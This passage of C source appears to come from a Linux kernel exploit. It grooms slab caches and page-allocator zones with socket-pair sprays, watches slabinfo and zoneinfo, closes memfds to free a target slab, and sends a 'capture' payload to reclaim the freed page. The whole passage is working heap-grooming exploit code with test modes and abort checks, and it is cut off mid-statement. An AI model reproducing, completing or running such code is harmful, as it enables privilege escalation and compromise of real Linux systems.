                    if (getsockopt(r6_warm[j][0], SOL_SOCKET,
                                   SO_SNDBUF, &snd, &sl) < 0 ||
                        snd < 65536 ||
                        wc[j] * 1024LL > (long long)snd - 65536LL)
                        r6_abortf(5, "ABORT-CAPTURE-PREP",
                                  "prewarm pair%d queue capacity "
                                  "count=%lld sndbuf=%d", j, wc[j],
                                  snd);
                }
            }
            for (long long i = 0; i < Nll; i++) {
                int dst = (i % 8 == 0) ? 0 : (int)(i % 7 + 1);
                r6_send_warm128(r6_warm[dst][0]);
            }
            long freed = 0;
            for (int j = 1; j < 8; j++) {
                for (;;) {
                    errno = 0;
                    ssize_t r = recv(r6_warm[j][1], r6_recv128, 128,
                                     MSG_DONTWAIT);
                    if (r == 128) {
                        freed++;
                        continue;
                    }
                    if (r < 0 && errno == EAGAIN)
                        break;
                    if (r < 0 && errno == EINTR)
                        continue;
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "prewarm recv pair%d rc=%zd errno=%d", j,
                              r, errno);
                }
            }
            if (freed != r6_discard_count)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "prewarm freed=%ld want discard=%ld", freed,
                          r6_discard_count);
        }
        if (r6_slab_read(&r6_spw) != 0 || !r6_spw.skbuff.ok ||
            !r6_spw.dma4k.ok)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "post-prewarm slabinfo unreadable");
        if (r6_zone_read(&r6_zpw) != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "post-prewarm zoneinfo unreadable");
        if (r6_zpw.hh != g_r6_hh0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "post-prewarm hh=%ld want=%ld", r6_zpw.hh,
                      g_r6_hh0);
        if (r6_f4k_calc(&r6_spw.dma4k, &r6_f4k_pw) != 0 ||
            r6_f4k_pw != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "post-prewarm dma4k F4k=%ld !=0/valid",
                      r6_f4k_pw);
        {
            long skbfree = r6_cache_free(&r6_spw.skbuff);
            if (skbfree < r6_target_skb)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "prewarm skbuff_free=%ld < target=%ld",
                          skbfree, r6_target_skb);
        }
        r6_A_floor = r6_zone_a_floor(&r6_zpw);
        r6_C_des = r6_A_floor + g_r6_hh0 + r6_zpw.cma + 4096;
        r6_A0 = r6_zone_A(&r6_zpw);
        r6_A0_req = 2 * r6_C_des + r6_A_floor + 8192;
        r6_F_after = r6_zpw.free_p;
        r6_max_hh_eff = r6_zone_max_hh_eff(&r6_zpw);
        if (r6_A0 < r6_A0_req)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "post-prewarm A0=%ld < A0_req=%ld", r6_A0,
                      r6_A0_req);
        {
            long need2 = r6_F_after - 2 * r6_C_des + 2048;
            if (need2 < 0)
                need2 = 0;
            need2 += 8192;
            long skbfree = r6_cache_free(&r6_spw.skbuff);
            if (skbfree < need2)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "prewarm skbuff_free=%ld < post threshold=%ld",
                          skbfree, need2);
        }

        /* ---- step 4c/4d/4e: anon cushion scratch ---- */
        r6_scratch_pages = 2 * r6_C_des;
        if (r6_scratch_pages <= 0 ||
            (unsigned long long)r6_scratch_pages >
                (unsigned long long)(SIZE_MAX / PAGE_SIZE_BYTES))
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "scratch pages invalid=%ld", r6_scratch_pages);
        {
            size_t slen = (size_t)r6_scratch_pages * PAGE_SIZE_BYTES;
            unsigned char *scr = mmap(NULL, slen, PROT_READ | PROT_WRITE,
                                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
            if (scr == MAP_FAILED)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "scratch mmap len=%zu failed errno=%d", slen,
                          errno);
            volatile unsigned char *vp = (volatile unsigned char *)scr;
            for (long i = 0; i < r6_scratch_pages; i++)
                vp[(size_t)i * PAGE_SIZE_BYTES] =
                    (unsigned char)(i & 0xff);
            for (long i = 1; i < r6_scratch_pages; i += 2) {
                for (;;) {
                    if (madvise(scr + (size_t)i * PAGE_SIZE_BYTES,
                                PAGE_SIZE_BYTES, MADV_DONTNEED) == 0)
                        break;
                    if (errno == EINTR)
                        continue;
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "madvise scratch page %ld failed errno=%d",
                              i, errno);
                }
            }
        }
        if (sched_getcpu() != GL_GROOM_CPU)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "post-scratch cpu=%d want=%d", sched_getcpu(),
                      GL_GROOM_CPU);
        {
            struct r6_zone_snap z;
            if (r6_zone_read(&z) != 0 ||
                z.hh != g_r6_hh0 ||
                r6_zone_A(&z) < r6_zone_a_floor(&z) + 512)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "post-scratch A=%ld hh=%ld floor=%ld failed",
                          r6_zone_A(&z), z.hh,
                          r6_zone_a_floor(&z));
            r6_A_post = r6_zone_A(&z);
        }

        /* ---- step 5: create D drain socket pairs ---- */
        r6_maxmsgs = r6_F_after - 2 * r6_C_des + 4096;
        if (r6_maxmsgs < 0)
            r6_maxmsgs = 0;
        {
            errno = 0;
            if (r6_pair_create(r6_drain[0], SOCK_DGRAM) != 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "drain pair0 create failed errno=%d", errno);
            int dsnd = 0;
            socklen_t dl = sizeof(dsnd);
            if (getsockopt(r6_drain[0][0], SOL_SOCKET, SO_SNDBUF,
                           &dsnd, &dl) < 0 ||
                dsnd < 16 * 1024 * 1024)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "drain getsockopt SNDBUF=%d invalid", dsnd);
            r6_per_cap = ((long)dsnd - 1) / GL_R6_DRAIN_TRUESIZE - 8;
            if (r6_per_cap <= 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "drain per_sock_cap=%ld <= 0", r6_per_cap);
            long long need = (long long)r6_maxmsgs + 4096;
            long long rawD = (need + r6_per_cap - 1) / r6_per_cap;
            if (rawD > GL_R6_DRAIN_PAIRS_MAX)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "drain D raw=%lld > %d (need=%lld cap=%ld; "
                          "requires glshape/headroom)", rawD,
                          GL_R6_DRAIN_PAIRS_MAX, need, r6_per_cap);
            int D = (int)(rawD < 16 ? 16 : rawD);
            if ((long long)D * r6_per_cap < need)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "drain capacity %lld*%ld < need=%lld", (long long)D,
                          r6_per_cap, need);
            r6_D = D;
            for (int i = 1; i < D; i++) {
                errno = 0;
                if (r6_pair_create(r6_drain[i], SOCK_DGRAM) != 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "drain pair%d create failed errno=%d", i,
                              errno);
            }
            r6_drain_n = D;
            r6_drain_per_sock_cap = r6_per_cap;
            r6_drain_msgs = 0;
            r6_drain_next = 0;
            memset(r6_drain_sock_sent, 0, sizeof(r6_drain_sock_sent));
        }

        /* ---- step 6: Phase 1 drain (target slab still FULL) ---- */
        {
            struct r6_slab_snap s1;
            struct r6_zone_snap z1;
            long f4k = 0;
            if (r6_slab_read(&s1) != 0 || !s1.dma4k.ok ||
                !s1.skbuff.ok ||
                r6_f4k_calc(&s1.dma4k, &f4k) != 0)
                r6_abortf(5, "ABORT-DRAIN",
                          "phase1 initial slabinfo invalid");
            if (r6_zone_read(&z1) != 0)
                r6_abortf(5, "ABORT-DRAIN",
                          "phase1 initial zoneinfo unreadable");
            long fl = r6_zone_a_floor(&z1);
            if (z1.hh != g_r6_hh0)
                r6_abortf(5, "ABORT-DRAIN",
                          "phase1 initial hh=%ld want=%ld", z1.hh,
                          g_r6_hh0);
            if (r6_zone_A(&z1) < fl + 512)
                r6_abortf(5, "ABORT-DRAIN",
                          "phase1 initial A=%ld < floor+512=%ld",
                          r6_zone_A(&z1), fl + 512);
            if (r6_cache_free(&s1.skbuff) < 512)
                r6_abortf(5, "ABORT-DRAIN",
                          "phase1 initial skbuff_free=%ld < 512",
                          r6_cache_free(&s1.skbuff));
            while (f4k == 0) {
                for (int b = 0; b < 32; b++)
                    r6_drain_send_one();
                if (r6_slab_read(&s1) != 0 || !s1.dma4k.ok ||
                    !s1.skbuff.ok ||
                    r6_f4k_calc(&s1.dma4k, &f4k) != 0)
                    r6_abortf(5, "ABORT-DRAIN",
                              "phase1 slabinfo invalid after send");
                if (r6_zone_read(&z1) != 0)
                    r6_abortf(5, "ABORT-DRAIN",
                              "phase1 zoneinfo unreadable after send");
                if (z1.hh != g_r6_hh0)
                    r6_abortf(5, "ABORT-DRAIN",
                              "phase1 hh=%ld want=%ld", z1.hh,
                              g_r6_hh0);
                if (f4k > 0)
                    break;
                fl = r6_zone_a_floor(&z1);
                if (r6_zone_A(&z1) < fl + 512)
                    r6_abortf(5, "ABORT-DRAIN",
                              "phase1 A=%ld < floor+512=%ld sent=%ld",
                              r6_zone_A(&z1), fl + 512,
                              r6_drain_msgs);
                if (r6_cache_free(&s1.skbuff) < 512)
                    r6_abortf(5, "ABORT-DRAIN",
                              "phase1 skbuff_free=%ld < 512 sent=%ld",
                              r6_cache_free(&s1.skbuff),
                              r6_drain_msgs);
                if (r6_drain_msgs > r6_maxmsgs)
                    r6_abortf(5, "ABORT-DRAIN",
                              "phase1 sent=%ld > M_bound=%ld without "
                              "fallback slab", r6_drain_msgs,
                              r6_maxmsgs);
            }
            r6_sent_phase1 = r6_drain_msgs;
            r6_F4k_phase1 = f4k;
            r6_A_phase1 = r6_zone_A(&z1);
            r6_skbfree_phase1 = r6_cache_free(&s1.skbuff);
        }

        /* ---- step 7: K2-f1 close 70 ref memfds ---- */
        {
            int closed = 0;
            for (size_t i = 0; i < pre_count; i++) {
                if (pre[i].mem_fd < 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "K2-f1 pre[%zu] memfd closed early", i);
                if (close(pre[i].mem_fd) != 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "K2-f1 close pre[%zu] failed errno=%d", i,
                              errno);
                pre[i].mem_fd = -1;
                closed++;
            }
            for (size_t i = 0; i + 1 < objects_per_slab; i++) {
                if (post[i].mem_fd < 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "K2-f1 post[%zu] memfd closed early", i);
                if (close(post[i].mem_fd) != 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "K2-f1 close post[%zu] failed errno=%d", i,
                              errno);
                post[i].mem_fd = -1;
                closed++;
            }
            if (closed != GL_R6_REF_COUNT)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "K2-f1 closed=%d want=%d", closed,
                          GL_R6_REF_COUNT);
        }

        /* ---- step 8: Phase 2a confirmation ---- */
        r6_confirm_empty(&r6_cres_2a);
        if (r6_f4k_calc(&r6_cres_2a.slab_end.dma4k, &r6_f4k_2a) != 0 ||
            r6_f4k_2a <= 0 ||
            r6_cache_free(&r6_cres_2a.slab_end.skbuff) < 128 ||
            r6_cres_2a.zone_end.hh != g_r6_hh0 ||
            r6_cres_2a.zone_end.pcp_batch[GL_GROOM_CPU] <= 8)
            r6_abortf(5, "ABORT-DRAIN",
                      "Phase2a post checks failed F4k=%ld skbuff_free=%ld "
                      "hh=%ld batch=%ld", r6_f4k_2a,
                      r6_cache_free(&r6_cres_2a.slab_end.skbuff),
                      r6_cres_2a.zone_end.hh,
                      r6_cres_2a.zone_end.pcp_batch[GL_GROOM_CPU]);

        /* ---- step 9: K2-f2 close 16 ballast memfds ---- */
        for (int k = 0; k < GL_R6_BALLAST_REF; k++) {
            int s = 13 + k;
            size_t idx = 1 + (size_t)s * objects_per_slab;
            if (!g_ballast || idx >= g_ballast_n ||
                g_ballast[idx].mem_fd < 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "K2-f2 ballast s=%d memfd missing", s);
            if (close(g_ballast[idx].mem_fd) != 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "K2-f2 close ballast s=%d failed errno=%d", s,
                          errno);
            g_ballast[idx].mem_fd = -1;
        }

#ifdef GL_R7_TPL_CAPTURE
        /* R7 step 10: release R=8 seed objects BEFORE final confirmation so
         * the confirmation loop consumes them and terminates on a fresh
         * order-0 fallback slab (leaving CPU2 dma4k cache with no free
         * objects). */
        /* ---- step 11: release R=8 dma4k seed messages ---- */
        if (r6_slab_read(&r6_seed_pre) != 0 || !r6_seed_pre.skbuff.ok ||
            !r6_seed_pre.dma4k.ok)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed pre slabinfo unreadable");
        for (int k = 0; k < 8; k++) {
            errno = 0;
            ssize_t rr = recv(r6_seed[1], r6_seed_rx, GL_R6_DRAIN_LEN,
                              MSG_DONTWAIT);
            if (rr != GL_R6_DRAIN_LEN) {
                int e = errno;
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "seed recv[%d] rc=%zd errno=%d (%s)", k, rr, e,
                          strerror(e));
            }
        }
        if (r6_slab_read(&r6_seed_post) != 0 || !r6_seed_post.skbuff.ok ||
            !r6_seed_post.dma4k.ok)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed post slabinfo unreadable");
        if (r6_seed_post.skbuff.num_slabs !=
                r6_seed_pre.skbuff.num_slabs ||
            r6_seed_post.skbuff.num_objs !=
                r6_seed_pre.skbuff.num_objs ||
            r6_seed_post.dma4k.num_slabs !=
                r6_seed_pre.dma4k.num_slabs ||
            r6_seed_post.dma4k.num_objs !=
                r6_seed_pre.dma4k.num_objs)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed changed slab counts skbuff=(%ld/%ld->%ld/%ld) "
                      "dma4k=(%ld/%ld->%ld/%ld)",
                      r6_seed_pre.skbuff.num_slabs,
                      r6_seed_pre.skbuff.num_objs,
                      r6_seed_post.skbuff.num_slabs,
                      r6_seed_post.skbuff.num_objs,
                      r6_seed_pre.dma4k.num_slabs,
                      r6_seed_pre.dma4k.num_objs,
                      r6_seed_post.dma4k.num_slabs,
                      r6_seed_post.dma4k.num_objs);
        if (r6_cache_free(&r6_seed_post.skbuff) < 64)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed skbuff_free=%ld < 64",
                      r6_cache_free(&r6_seed_post.skbuff));
        r6_seed_dma_free = r6_cache_free(&r6_seed_post.dma4k);
        if (r6_seed_dma_free < 2)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed dma4k_free=%ld < 2", r6_seed_dma_free);
        if (r6_f4k_calc(&r6_seed_post.dma4k, &r6_seed_f4k) != 0 ||
            r6_seed_f4k <= 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed dma4k F4k=%ld invalid", r6_seed_f4k);

        /* R7 step 11: final confirmation (after seed release) */
        /* ---- step 10: final confirmation ---- */
        r6_confirm_empty(&r6_cres_final);
        if (r6_f4k_calc(&r6_cres_final.slab_end.dma4k,
                        &r6_f4k_final) != 0 ||
            r6_f4k_final <= 0 ||
            r6_cres_final.zone_end.hh != g_r6_hh0 ||
            r6_cres_final.zone_end.pcp_batch[GL_GROOM_CPU] <= 8)
            r6_abortf(5, "ABORT-DRAIN",
                      "final confirm post checks failed F4k=%ld hh=%ld "
                      "batch=%ld", r6_f4k_final,
                      r6_cres_final.zone_end.hh,
                      r6_cres_final.zone_end.pcp_batch[GL_GROOM_CPU]);
#ifdef GL_R7_TPL_CAPTURE
        if (r6_cache_free(&r6_cres_final.slab_end.dma4k) != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "R7 final confirm slabinfo_free(dma4k)=%ld != 0",
                      r6_cache_free(&r6_cres_final.slab_end.dma4k));
#endif

#else
        /* ---- step 10: final confirmation ---- */
        r6_confirm_empty(&r6_cres_final);
        if (r6_f4k_calc(&r6_cres_final.slab_end.dma4k,
                        &r6_f4k_final) != 0 ||
            r6_f4k_final <= 0 ||
            r6_cres_final.zone_end.hh != g_r6_hh0 ||
            r6_cres_final.zone_end.pcp_batch[GL_GROOM_CPU] <= 8)
            r6_abortf(5, "ABORT-DRAIN",
                      "final confirm post checks failed F4k=%ld hh=%ld "
                      "batch=%ld", r6_f4k_final,
                      r6_cres_final.zone_end.hh,
                      r6_cres_final.zone_end.pcp_batch[GL_GROOM_CPU]);
#ifdef GL_R7_TPL_CAPTURE
        if (r6_cache_free(&r6_cres_final.slab_end.dma4k) != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "R7 final confirm slabinfo_free(dma4k)=%ld != 0",
                      r6_cache_free(&r6_cres_final.slab_end.dma4k));
#endif

        /* ---- step 11: release R=8 dma4k seed messages ---- */
        if (r6_slab_read(&r6_seed_pre) != 0 || !r6_seed_pre.skbuff.ok ||
            !r6_seed_pre.dma4k.ok)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed pre slabinfo unreadable");
        for (int k = 0; k < 8; k++) {
            errno = 0;
            ssize_t rr = recv(r6_seed[1], r6_seed_rx, GL_R6_DRAIN_LEN,
                              MSG_DONTWAIT);
            if (rr != GL_R6_DRAIN_LEN) {
                int e = errno;
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "seed recv[%d] rc=%zd errno=%d (%s)", k, rr, e,
                          strerror(e));
            }
        }
        if (r6_slab_read(&r6_seed_post) != 0 || !r6_seed_post.skbuff.ok ||
            !r6_seed_post.dma4k.ok)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed post slabinfo unreadable");
        if (r6_seed_post.skbuff.num_slabs !=
                r6_seed_pre.skbuff.num_slabs ||
            r6_seed_post.skbuff.num_objs !=
                r6_seed_pre.skbuff.num_objs ||
            r6_seed_post.dma4k.num_slabs !=
                r6_seed_pre.dma4k.num_slabs ||
            r6_seed_post.dma4k.num_objs !=
                r6_seed_pre.dma4k.num_objs)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed changed slab counts skbuff=(%ld/%ld->%ld/%ld) "
                      "dma4k=(%ld/%ld->%ld/%ld)",
                      r6_seed_pre.skbuff.num_slabs,
                      r6_seed_pre.skbuff.num_objs,
                      r6_seed_post.skbuff.num_slabs,
                      r6_seed_post.skbuff.num_objs,
                      r6_seed_pre.dma4k.num_slabs,
                      r6_seed_pre.dma4k.num_objs,
                      r6_seed_post.dma4k.num_slabs,
                      r6_seed_post.dma4k.num_objs);
        if (r6_cache_free(&r6_seed_post.skbuff) < 64)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed skbuff_free=%ld < 64",
                      r6_cache_free(&r6_seed_post.skbuff));
        r6_seed_dma_free = r6_cache_free(&r6_seed_post.dma4k);
        if (r6_seed_dma_free < 2)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed dma4k_free=%ld < 2", r6_seed_dma_free);
        if (r6_f4k_calc(&r6_seed_post.dma4k, &r6_seed_f4k) != 0 ||
            r6_seed_f4k <= 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "seed dma4k F4k=%ld invalid", r6_seed_f4k);

#endif
#ifndef GL_DEVICE_BUILD
        if (r6_test_mode_is("TPL_MULTI")) {
            for (int k = 0; k < 2; k++) {
                errno = 0;
                ssize_t tr = recv(r6_test_o3_pair[k][1], r6_test_48k,
                                  48832, MSG_DONTWAIT);
                if (tr != 48832)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "TPL_MULTI release[%d] recv=%zd errno=%d",
                              k, tr, errno);
                close(r6_test_o3_pair[k][0]);
                close(r6_test_o3_pair[k][1]);
                r6_test_o3_pair[k][0] = -1;
                r6_test_o3_pair[k][1] = -1;
            }
            printf("[r6-test] TPL_MULTI released 2 held order3 blocks\n");
            fflush(stdout);
        }
#endif
        /* ---- step 12: final baseline (last read before close) ---- */
#ifndef GL_DEVICE_BUILD
        int r6_test_pair[2] = {-1, -1};
        if (r6_test_mode_is("STEAL_DMA") ||
            r6_test_mode_is("STEAL_SKB")) {
            if (r6_pair_create(r6_test_pair, SOCK_DGRAM) != 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "test pair create failed errno=%d", errno);
        }
#endif
        if (r6_leak_mem_fd < 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "A memfd unexpectedly closed");
        if (sched_getcpu() != GL_GROOM_CPU)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "pre-baseline cpu=%d want=%d", sched_getcpu(),
                      GL_GROOM_CPU);
#ifndef GL_DEVICE_BUILD
        if (r6_test_mode_is("PCPHIGH"))
            r6_test_pause("prebaseline", target_page);
#endif
        if (r6_slab_read(&r6_pre_s) != 0 || !r6_pre_s.mm.ok ||
            !r6_pre_s.skbuff.ok || !r6_pre_s.dma4k.ok)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "final baseline slabinfo unreadable");
        if (r6_zone_read(&r6_pre_z) != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "final baseline zoneinfo unreadable");
        if (r6_f4k_calc(&r6_pre_s.dma4k, &r6_f4k_post) != 0 ||
            r6_f4k_post <= 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "final baseline dma4k F4k=%ld invalid",
                      r6_f4k_post);
        if (r6_pre_z.hh != g_r6_hh0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "final baseline hh=%ld want=%ld", r6_pre_z.hh,
                      g_r6_hh0);
        r6_A_final = r6_zone_A(&r6_pre_z);
        {
            long fl = r6_zone_a_floor(&r6_pre_z);
#ifdef GL_R7_TPL_CAPTURE
            long need = fl + 256 + GL_R7_TPL_MSGS_MAX + 64;
            if (r6_A_final < need)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "R7 final baseline A=%ld < floor+256+maxmsgs+64=%ld",
                          r6_A_final, need);
            if (r6_pre_s.dma4k.objsize != 4096 ||
                r6_pre_s.dma4k.objperslab != 8 ||
                r6_pre_s.dma4k.pagesperslab != 8 ||
                r6_pre_s.mm.objperslab != 36 ||
                r6_pre_s.mm.pagesperslab != 8)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "R7 slab geometry dma4k=%ld/%ld/%ld mm=%ld/%ld",
                          r6_pre_s.dma4k.objsize,
                          r6_pre_s.dma4k.objperslab,
                          r6_pre_s.dma4k.pagesperslab,
                          r6_pre_s.mm.objperslab,
                          r6_pre_s.mm.pagesperslab);
            if (r6_cache_free(&r6_pre_s.skbuff) <
                GL_R7_TPL_MSGS_MAX + 512)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "R7 final baseline skbuff_free=%ld < %d",
                          r6_cache_free(&r6_pre_s.skbuff),
                          GL_R7_TPL_MSGS_MAX + 512);
            if (r6_pre_s.dma4k.num_slabs !=
                    r6_cres_final.slab_end.dma4k.num_slabs ||
                r6_pre_s.dma4k.num_objs !=
                    r6_cres_final.slab_end.dma4k.num_objs ||
                r6_f4k_post != r6_f4k_final)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "R7 confirm->baseline dma4k changed "
                          "(%ld/%ld/F%ld vs %ld/%ld/F%ld)",
                          r6_pre_s.dma4k.num_slabs,
                          r6_pre_s.dma4k.num_objs, r6_f4k_post,
                          r6_cres_final.slab_end.dma4k.num_slabs,
                          r6_cres_final.slab_end.dma4k.num_objs,
                          r6_f4k_final);
            {
                int snd = 0;
                socklen_t sl = sizeof(snd);
                if (getsockopt(r6_cap[0], SOL_SOCKET, SO_SNDBUF, &snd,
                               &sl) < 0 || snd < 16 * 1024 * 1024)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "R7 cap sndbuf=%d < 16MiB", snd);
                long cap = (long)((snd - 1) / GL_R6_DRAIN_TRUESIZE) - 8;
                if (cap < GL_R7_TPL_MSGS_MAX)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "R7 cap capacity=%ld < maxmsgs=%d", cap,
                              GL_R7_TPL_MSGS_MAX);
            }
#else
            if (r6_A_final < fl + 256)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "final baseline A=%ld < floor+256=%ld",
                          r6_A_final, fl + 256);
            if (r6_cache_free(&r6_pre_s.skbuff) < 64)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "final baseline skbuff_free=%ld < 64",
                          r6_cache_free(&r6_pre_s.skbuff));
            if (r6_cache_free(&r6_pre_s.dma4k) < 2)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "final baseline dma4k_free=%ld < 2",
                          r6_cache_free(&r6_pre_s.dma4k));
#endif
        }
        r6_pcp0 = r6_pre_z.pcp_count[GL_GROOM_CPU];
        r6_pcp_high = r6_pre_z.pcp_high[GL_GROOM_CPU];
        if (r6_pre_z.pcp_batch[GL_GROOM_CPU] <= 8)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "final baseline pcp batch=%ld <=8",
                      r6_pre_z.pcp_batch[GL_GROOM_CPU]);
#ifndef GL_R7_TPL_CAPTURE
        if (r6_pcp0 > r6_pcp_high - 2)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "final baseline pcp0=%ld pageset_high=%ld batch=%ld "
                      "(want pcp0<=high-2, batch>8)", r6_pcp0,
                      r6_pcp_high,
                      r6_pre_z.pcp_batch[GL_GROOM_CPU]);
#endif
        r6_mm_pre_slabs = r6_pre_s.mm.num_slabs;
        r6_mm_pre_objs = r6_pre_s.mm.num_objs;
        r6_mm_pre_active = r6_pre_s.mm.active_objs;
        r6_skb_pre_ns = r6_pre_s.skbuff.num_slabs;
        r6_skb_pre_no = r6_pre_s.skbuff.num_objs;
        r6_dma_pre_ns = r6_pre_s.dma4k.num_slabs;
        r6_dma_pre_no = r6_pre_s.dma4k.num_objs;
        r6_free_pre = r6_pre_z.free_p;
#ifndef GL_DEVICE_BUILD
        if (r6_test_mode_is("STEAL_DMA")) {
            long prev_ns = -1;
            int done = 0;
            for (long i = 0; i < 3000 && !done; i++) {
                r6_send_drain_payload(r6_test_pair[0], "steal-dma");
                struct r6_slab_snap t;
                if (r6_slab_read(&t) == 0 && t.dma4k.ok) {
                    if (prev_ns >= 0 &&
                        t.dma4k.num_slabs > prev_ns) {
                        for (int j = 0; j < 7; j++)
                            r6_send_drain_payload(r6_test_pair[0],
                                                  "steal-dma");
                        printf("[r6-test] STEAL_DMA filled new dma4k slab "
                               "(slabs %ld -> %ld) after %ld msgs\n",
                               prev_ns, t.dma4k.num_slabs, i + 1);
                        fflush(stdout);
                        done = 1;
                        break;
                    }
                    prev_ns = t.dma4k.num_slabs;
                }
            }
            if (!done)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "STEAL_DMA hook did not observe new slab");
        }
        if (r6_test_mode_is("STEAL_SKB")) {
            struct r6_slab_snap t0;
            if (r6_slab_read(&t0) != 0 || !t0.skbuff.ok)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "STEAL_SKB baseline slabinfo failed");
            long free_vis = r6_cache_free(&t0.skbuff);
            if (free_vis < 0 || free_vis > 19000)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "STEAL_SKB free_vis=%ld out of range", free_vis);
            long sent = free_vis;
            for (long i = 0; i < free_vis; i++)
                r6_send_warm128(r6_test_pair[0]);
            long prev_ns = t0.skbuff.num_slabs;
            int done = 0;
            for (long i = 0; i < 2000 && !done; i++) {
                r6_send_warm128(r6_test_pair[0]);
                sent++;
                struct r6_slab_snap t;
                if (r6_slab_read(&t) == 0 && t.skbuff.ok &&
                    t.skbuff.num_slabs > prev_ns) {
                    for (int j = 0; j < 24; j++) {
                        r6_send_warm128(r6_test_pair[0]);
                        sent++;
                    }
                    printf("[r6-test] STEAL_SKB filled new skbuff "
                           "slab (slabs %ld -> %ld) after %ld msgs\n",
                           prev_ns, t.skbuff.num_slabs, sent);
                    fflush(stdout);
                    done = 1;
                    break;
                }
            }
            if (!done)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "STEAL_SKB hook did not observe new slab");
        }
        if (r6_test_mode_is("H") || r6_test_mode_is("ISO") ||
            r6_test_mode_is("FALLBACK"))
            r6_test_pause("preclose", target_page);
#endif

        /* ---- step 13/14: close(A) -> single capture send, NO syscall in
         *                  between ---- */
        {
            int cr = close(r6_leak_mem_fd);
            r6_leak_mem_fd = -1;
            if (cr != 0) {
                int ce = errno;
                r6_abortf(6, "ABORT-CAPTURE-SEND",
                          "close(A memfd) failed errno=%d (%s)", ce,
                          strerror(ce));
            }
        }
#ifdef GL_R7_TPL_CAPTURE
        long r7_base_f4k = r6_f4k_post;
        long r7_f4k_delta = 0;
        r7_tpl_capture_loop(&r6_pre_s, r7_base_f4k, &r7_f4k_delta);
#else
        errno = 0;
        ssize_t r6_sr = send(r6_cap[0], r6_cap_payload, GL_R6_CAP_LEN,
                             MSG_DONTWAIT);
        int r6_se = errno;
        if (r6_sr != GL_R6_CAP_LEN)
            r6_abortf(6, "ABORT-CAPTURE-SEND",
                      "send rc=%zd errno=%d (%s) want=%d", r6_sr, r6_se,
                      strerror(r6_se), GL_R6_CAP_LEN);
#endif

        /* ---- step 15: post-send fail-closed verification ---- */
        int r6_post_read_ok = 1;
        if (r6_slab_read(&r6_post_s) != 0 || !r6_post_s.mm.ok ||
            !r6_post_s.skbuff.ok || !r6_post_s.dma4k.ok)
            r6_post_read_ok = 0;
        if (r6_zone_read(&r6_post_z) != 0)
            r6_post_read_ok = 0;
        if (!r6_post_read_ok)
            r6_abortf(6, "ABORT-CAPTURE-VERIFY",
                      "post-send slabinfo/zoneinfo unreadable");
        r6_pcp1 = r6_post_z.pcp_count[GL_GROOM_CPU];
        r6_free_post = r6_post_z.free_p;
        int mm_guard = (r6_post_s.mm.num_slabs == r6_mm_pre_slabs - 1 &&
